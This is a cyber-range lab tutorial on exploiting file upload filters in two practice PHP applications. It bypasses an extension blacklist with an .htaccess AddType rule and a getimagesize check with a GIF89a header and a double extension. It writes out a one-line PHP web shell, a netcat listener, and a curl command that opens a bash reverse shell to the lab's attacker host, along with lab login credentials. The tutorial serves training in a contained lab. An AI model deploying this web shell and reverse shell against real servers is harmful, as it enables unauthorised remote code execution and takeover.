## **INTRODUCTION**

File upload vulnerabilities are when a web server allows users to upload files to its filesystem without sufficiently validating things like their name, type, contents, or size. Like the Insecure File Upload 101 scenario, this tutorial focuses on the exploitation of a File Upload functionality in a more difficult mode on both web applications that we will see.

There are two more methods to bypass and exploit File Upload defenses:

- Blacklisted Extension Bypass
    
- File Type Bypass
    

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with a Kali VM.

Browser-based access is provided via the web service for GUI.

|**VM**|**IP/URL**|**Username**|**Password**|
|---|---|---|---|
|Kali|192.168.125.150|rangeadmin|password_CR1|
|application 1|http://192.168.125.100/Fupload/upload1.php|N/A|N/A|
|application 2|http://192.168.125.100:8080|N/A|N/A|

For VPN access steps see the Rules section.

### **BLACKLISTED EXTENSION BYPASS**

In this section, we will go over a technique to bypass blacklisted file extension uploads by using htaccess files.

We will use the application running on port 80 at this URL `http://192.168.125.100/Fupload/upload1.php`.

When we access the application on the browser, It will look as below:

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/e69ed68a_1site.png)

The application is running on PHP therefore if we are able to upload PHP files we can run arbitrary code. From the text displayed, we are told PHP files are restricted.

Let's try to upload a PHP file to confirm this! Create & upload a file named test.php.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/4e48baba_uploadtest.png)

The upload fails and we get no feedback. If you upload a normal file such as an image, it will be successfully uploaded.

### **The Bypass via htaccess**

What are .htaccess files?

> .htaccess files (or "distributed configuration files") provide a way to make configuration changes on a per-directory basis. A file, containing one or more configuration directives, is placed in a particular document directory, and the directives apply to that directory, and all subdirectories thereof. It allows us to make changes to the configurations of the site without having to edit server configuration files.
> 
> _Source: https://httpd.apache.org/docs/2.4/howto/htaccess.html_

In the htaccess file, we can configure an AddType directive that allows us to execute PHP with an extension of our choice.

> The AddType directive maps the given filename extensions onto the specified content type.
> 
> https://httpd.apache.org/docs/2.4/mod/mod_mime.html#addtype

Create a **.htaccess** with the below config. Here we set up files with **.franko** extension to be executed as PHP files. You can therefore apply an extension of your choice.

```
AddType application/x-httpd-php .franko
```

Since files beginning with a dot in Linux are hidden by default don't forget to show hidden files if you can't view it. Now you can upload your .htaccess file.

As shown below we are uploading and intercepting the request in burp. This is not a necessary step, just confirming our upload is as we intend.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/f0b2dc43_addextensionburp.png)

After the htaccess file is successfully uploaded, let's create a file with the below PHP code

```
<?php system($_REQUEST['cmd']);?>
```

Save it as execute.franko or your custom extension if you set a different one and upload it.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/5c5e9e49_uploaded.png)

We can access the file in the upload folder with the below url. By supplying id as an input the cmd parameter we confirm code execution.

```
http://192.168.125.100/Fupload/execute.franko?cmd=id
```

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/2e6ad057_idcommand.png)

We will get the reverse shell using the curl command, so open a Netcat listener first on a terminal and put the command below:

```
nc -lvnp 1234
```

Open another terminal and paste the below command:

```
curl -G --data-urlencode "cmd=/bin/bash -c '/bin/bash -i >& /dev/tcp/192.168.125.150/1234 0>&1 &'" http://192.168.125.100/Fupload/execute.franko
```

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/45caa257_gotshell.png)

Good, we got a reverse shell! We successfully bypassed the defense and gained a reverse shell.

Now let's find the flag. We can go back with `cd ..` to see if in the parent directory has any flag file.

List the contents of the directory.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/beea9535_flag1.png)

There is the **flag.txt** file, just cat it and the flag text is inside.

## **FILE TYPE BYPASS**

In this section, we are looking at bypassing file upload defenses by using file headers of allowed file types but using malicious content in the rest of the file. The file headers are used to determine what type of file is uploaded.

We will be targeting the application running at this URL `http://192.168.125.100:8080`. The application hints to us that it is using getimagesize function.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/919790a0_site2.png)

> To bypass getimagesize() function we should understand what the function is first. Check this: https://www.php.net/manual/en/function.getimagesize.php

Let's try to upload a test.php file to confirm that it is restricted.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/a7e89332_cannotallow.png)

We get a response of **We only accept GIF and JPEG images**.

To bypass this we will create a PHP file and will modify the beginning of the file by adding a GIF header. The GIF Header is **GIF89a**. This will trick the file to interpret our file as a GIF file since it's using the getimagesize function.

The file will have the below contents, we will save it as shell.gif.

```
GIF89a
<?php phpinfo(); ?>
```

Upload it and you will see that we have successfully bypassed the defense and click the button **UPLOADED**.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/95a90ac7_uploaded.png)

It will go directly to the location where the file is stored. The browser is unable to render it as it is not a fully valid gif file.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/8bba6f88_error.png)

Due to the gif extension, the server will also not be in a position to execute the code we embedded. We can try using the double extension trick in case the application is validating the extension.

Rename the file shell.gif to **shell.gif.php**. You can also try .php only to confirm if the application is validating the file extension. Try again to upload and execute.

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/62a5efa5_phpinfo.png)

If we change the PHP info code and put another PHP code like:

```
<?php system($_REQUEST['cmd']);?>
```

Upload again the file and execute the id command in the browser.

```
http://192.168.125.100:8080/uploads/shell.gif.php?cmd=id
```

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/08482a8b_getid.png)

Good, we got remote code execution, try now to get a reverse shell.

```
nc -lvnp 1234
```

```
curl -G --data-urlencode "cmd=/bin/bash -c '/bin/bash -i >& /dev/tcp/192.168.125.150/1234 0>&1 &'" http://192.168.125.100:8080/uploads/shell.gif.php
```

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/b50b72d3_gotshell.png)

Ok now to get the flag we need to go back using `cd ..` then do `ls`

Next cat the **flag.txt**

![](https://cdn.cyberranges.com/public/user/63bbcc906fc188001dbd002d/e5282afd_flag2.png)

We have successfully found the second flag.

# **REFERENCES**

- https://github.com/LunaM00n/File-Upload-Lab.git
    

# **CONCLUSION**

We have successfully exploited additional file upload vulnerabilities with not-so-well-setup security filters.

Go ahead and answer the questions provided.